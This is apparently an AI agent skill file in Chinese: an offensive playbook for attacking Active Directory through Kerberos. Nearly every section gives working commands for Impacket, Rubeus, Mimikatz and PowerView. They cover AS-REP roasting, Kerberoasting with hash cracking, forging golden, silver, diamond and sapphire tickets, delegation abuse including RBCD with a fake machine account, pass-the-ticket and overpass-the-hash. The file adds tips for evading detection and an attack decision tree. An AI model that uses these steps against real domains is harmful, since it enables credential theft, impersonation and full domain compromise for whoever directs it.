---
name: active-directory-kerberos-attacks
description: >-
  AD Kerberos 攻击——AS-REP roasting 打 AD 认证时用。
category: system
layer: technique
tags: [technique, system, active, directory, kerberos]
---

# 技能：Kerberos 攻击剧本 —— 专家 AD 攻击指南

> **加载判据**：面向 AD 环境的专家级 Kerberos 攻击技术。

## 1. Kerberos 认证入门

```
客户端              KDC (DC)              服务
  │                   │                     │
  │── AS-REQ ────────→│                     │  (1) 用用户凭据请求 TGT
  │←─ AS-REP ─────────│                     │  (2) 接收 TGT（用 krbtgt 哈希加密）
  │                   │                     │
  │── TGS-REQ ───────→│                     │  (3) 提交 TGT，请求服务票据
  │←─ TGS-REP ────────│                     │  (4) 接收 TGS（用服务哈希加密）
  │                   │                     │
  │── AP-REQ ─────────────────────────────→│  (5) 向服务提交 TGS
  │←─ AP-REP ──────────────────────────────│  (6) 双向认证（可选）
```## 2. AS-REP Roasting 攻击
带有“不需要 Kerberos 预认证”选项的用户，可以在不知道其密码的情况下被查询 AS-REP。

### 枚举存在漏洞的用户

```bash
# Impacket —— 从 Linux
GetNPUsers.py DOMAIN/ -usersfile users.txt -dc-ip DC_IP -format hashcat -outputfile asrep.txt

# Impacket —— 带域凭据（自动枚举）
GetNPUsers.py DOMAIN/user:password -dc-ip DC_IP -request

# Rubeus —— 从 Windows（已加域）
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt

# PowerView —— 枚举用户
Get-DomainUser -PreauthNotRequired | Select-Object samaccountname
```

### 破解 AS-REP 哈希

```bash
# Hashcat 模式 18200
hashcat -m 18200 asrep.txt rockyou.txt --rules-file best64.rule

# John
john asrep.txt --wordlist=rockyou.txt
```## 3. Kerberoasting 攻击
任何域用户都可以为带有 SPN 的账户请求 TGS。该 TGS 用服务账户的 NTLM 哈希加密。

### 请求服务票据

```bash
# Impacket
GetUserSPNs.py DOMAIN/user:password -dc-ip DC_IP -request -outputfile tgs.txt

# Rubeus（从 Windows）
Rubeus.exe kerberoast /outfile:tgs.txt

# Rubeus —— 针对特定 SPN / 高价值账户
Rubeus.exe kerberoast /user:svc_sql /outfile:tgs_sql.txt

# PowerView + 手动请求
Get-DomainUser -SPN | Select-Object samaccountname,serviceprincipalname
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/db.domain.com"
```

### 破解 TGS 哈希

```bash
# Hashcat 模式 13100 (RC4) 或 19700 (AES)
hashcat -m 13100 tgs.txt rockyou.txt --rules-file best64.rule

# RC4 票据的破解速度远快于 AES256 —— 尽可能瞄准 RC4
# Rubeus：/tgtdeleg 会在某些配置下强制使用 RC4
Rubeus.exe kerberoast /tgtdeleg
```## 4. 票据伪造 —— 金票、银票、钻石票、蓝宝石票

### 金票（Golden Ticket）

使用 `krbtgt` 哈希伪造 TGT → 冒充任意用户，包括不存在的用户。

```bash
# Impacket —— 伪造金票
ticketer.py -nthash KRBTGT_HASH -domain-sid S-1-5-21-... -domain DOMAIN.COM administrator

# Mimikatz
kerberos::golden /user:administrator /domain:DOMAIN.COM /sid:S-1-5-21-... /krbtgt:KRBTGT_HASH /ptt

# Rubeus
Rubeus.exe golden /rc4:KRBTGT_HASH /user:administrator /domain:DOMAIN.COM /sid:S-1-5-21-... /ptt
```

**前置条件**：krbtgt NTLM 哈希（来自 DCSync 或 NTDS.dit）
**持久化**：直到 krbtgt 密码被修改**两次**之前都有效

### 银票（Silver Ticket）

使用服务账户的哈希伪造 TGS → 只能访问特定服务，不与 KDC 交互。

```bash
# Impacket —— 为 CIFS（文件共享）伪造银票
ticketer.py -nthash SERVICE_HASH -domain-sid S-1-5-21-... -domain DOMAIN.COM -spn cifs/target.domain.com administrator

# Mimikatz
kerberos::golden /user:administrator /domain:DOMAIN.COM /sid:S-1-5-21-... /target:target.domain.com /service:cifs /rc4:SERVICE_HASH /ptt
```

| 目标服务 | SPN 格式 | 用途 |
|---|---|---|
| 文件共享 | `cifs/host` | 访问 SMB 共享 |
| WinRM | `http/host` | 远程 PowerShell |
| LDAP | `ldap/dc` | 类似 DCSync 的查询 |
| MSSQL | `MSSQLSvc/host:1433` | 数据库访问 |
| Exchange | `http/mail.domain.com` | 邮箱访问 |

### 钻石票（Diamond Ticket）

修改一张合法签发的 TGT → 比金票更难检测。

```bash
# Rubeus —— 请求真实 TGT 然后修改 PAC
Rubeus.exe diamond /krbkey:KRBTGT_AES256 /user:administrator /domain:DOMAIN.COM /dc:DC01.DOMAIN.COM /ticketuser:targetadmin /ticketuserid:500 /groups:512 /ptt
```

**优势**：票据的元数据（时间戳、enc type）与真实 TGT 签发一致。

### 蓝宝石票（Sapphire Ticket）

使用 S4U2Self 为目标用户获取真实 PAC，然后将其嵌入伪造的票据。

```bash
# Rubeus
Rubeus.exe diamond /krbkey:KRBTGT_AES256 /ticketuser:administrator /ticketuserid:500 /groups:512 /tgtdeleg /ptt
```

**优势**：PAC 是来自 KDC 的真实副本，检测极其困难。
## 5. 委派攻击

### 无约束委派

启用了无约束委派的主机会在内存中存储用户 TGT。

```bash
# 枚举（PowerView）
Get-DomainComputer -Unconstrained | Select-Object dnshostname

# 强制管理员认证 → 捕获 TGT（Rubeus 监控模式）
Rubeus.exe monitor /interval:5 /nowrap

# 通过 PrinterBug / PetitPotam 触发 → DC 发起认证 → 捕获 TGT
SpoolSample.exe DC01.domain.com COMPROMISED_HOST.domain.com
```

### 约束委派（S4U2Proxy）

```bash
# 枚举
Get-DomainComputer -TrustedToAuth | Select-Object dnshostname,msds-allowedtodelegateto

# S4U2Self + S4U2Proxy → 以任意用户身份获取允许服务的 TGS
getST.py -spn cifs/target.domain.com -impersonate administrator DOMAIN/svc_account:password -dc-ip DC_IP

# Rubeus
Rubeus.exe s4u /user:svc_account /rc4:HASH /impersonateuser:administrator /msdsspn:cifs/target.domain.com /ptt
```

### 基于资源的约束委派（RBCD）

需要对目标上的 `msDS-AllowedToActOnBehalfOfOtherIdentity` 具有写权限。

```bash
# 1. 创建或控制一个计算机账户（MAQ > 0）
addcomputer.py -computer-name 'FAKE$' -computer-pass 'P@ss123' -dc-ip DC_IP DOMAIN/user:password

# 2. 在目标上设置 RBCD
rbcd.py -delegate-from 'FAKE$' -delegate-to 'TARGET$' -dc-ip DC_IP -action write DOMAIN/user:password

# 3. 从受控账户执行 S4U2Self + S4U2Proxy
getST.py -spn cifs/TARGET.DOMAIN.COM -impersonate administrator DOMAIN/'FAKE$':'P@ss123' -dc-ip DC_IP

# 4. 使用该票据
export KRB5CCNAME=administrator.ccache
psexec.py -k -no-pass DOMAIN/administrator@TARGET.DOMAIN.COM
```## 6. Pass-the-Ticket 与 Overpass-the-Hash

### 票据传递（Pass-the-Ticket）```bash
# Impacket —— 使用 .ccache 票据
export KRB5CCNAME=/path/to/ticket.ccache
psexec.py -k -no-pass DOMAIN/administrator@target.domain.com

# Mimikatz —— 将 .kirbi 票据注入会话
kerberos::ptt ticket.kirbi

# Rubeus
Rubeus.exe ptt /ticket:base64_ticket_blob
```

### Overpass-the-Hash（Pass-the-Key）

使用 NTLM 哈希请求 Kerberos TGT → 纯 Kerberos 认证（避免 NTLM 日志记录）。

```bash
# Impacket
getTGT.py DOMAIN/user -hashes :NTLM_HASH -dc-ip DC_IP
export KRB5CCNAME=user.ccache

# Rubeus（从 Windows）
Rubeus.exe asktgt /user:administrator /rc4:NTLM_HASH /ptt

# Mimikatz
sekurlsa::pth /user:administrator /domain:DOMAIN.COM /ntlm:NTLM_HASH /run:cmd.exe
```## 7. Kerberos 双跳问题

当跨两跳（A → B → C）使用 Kerberos 认证时，B 默认无法将 A 的凭据转发给 C。

### 解决方案

| 方法 | 方式 | 风险 |
|---|---|---|
| CredSSP | 将真实凭据发送给 B | 凭据暴露 |
| B 上的无约束委派 | B 存储 A 的 TGT | 权限过高 |
| 约束委派 | 允许 B 委派到 C | 首选 —— 范围受限 |
| RBCD | C 信任 B 进行委派 | 现代、灵活 |
| 嵌套 Invoke-Command | 嵌套会话中的 `-Credential` 参数 | 在脚本中暴露密码 |
## 8. Kerberos 攻击决策树

```
AD 环境 —— 瞄准 Kerberos
│
├── 拥有域用户凭据？
│   ├── Kerberoast → 破解服务账户哈希（§3）
│   ├── 枚举未启用预认证的用户 → AS-REP roast（§2）
│   ├── 枚举委派 → 无约束/约束/RBCD（§5）
│   └── 枚举高价值账户的 SPN
│
├── 拥有服务账户哈希？
│   ├── 为该服务伪造银票（§4）
│   └── 若为约束委派 → S4U2Proxy 链（§5）
│
├── 拥有 krbtgt 哈希？
│   ├── 金票 → 任意用户、任意服务（§4）
│   ├── 钻石票 → 更隐蔽的伪造（§4）
│   └── 蓝宝石票 → 最难检测（§4）
│
├── 已控制一台启用无约束委派的主机？
│   ├── 监控传入的 TGT（Rubeus monitor）
│   ├── 强制 DC 认证（PrinterBug/PetitPotam）
│   └── 捕获 DC 的 TGT → DCSync
│
├── 能写入目标的 msDS-AllowedToActOnBehalfOfOtherIdentity？
│   └── RBCD 攻击（§5）→ 创建机器账户 + 委派
│
├── 有 NTLM 哈希但需要 Kerberos 认证？
│   └── Overpass-the-Hash → 请求 TGT（§6）
│
└── 有 .kirbi / .ccache 票据？
    └── Pass-the-Ticket → 直接使用（§6）
```
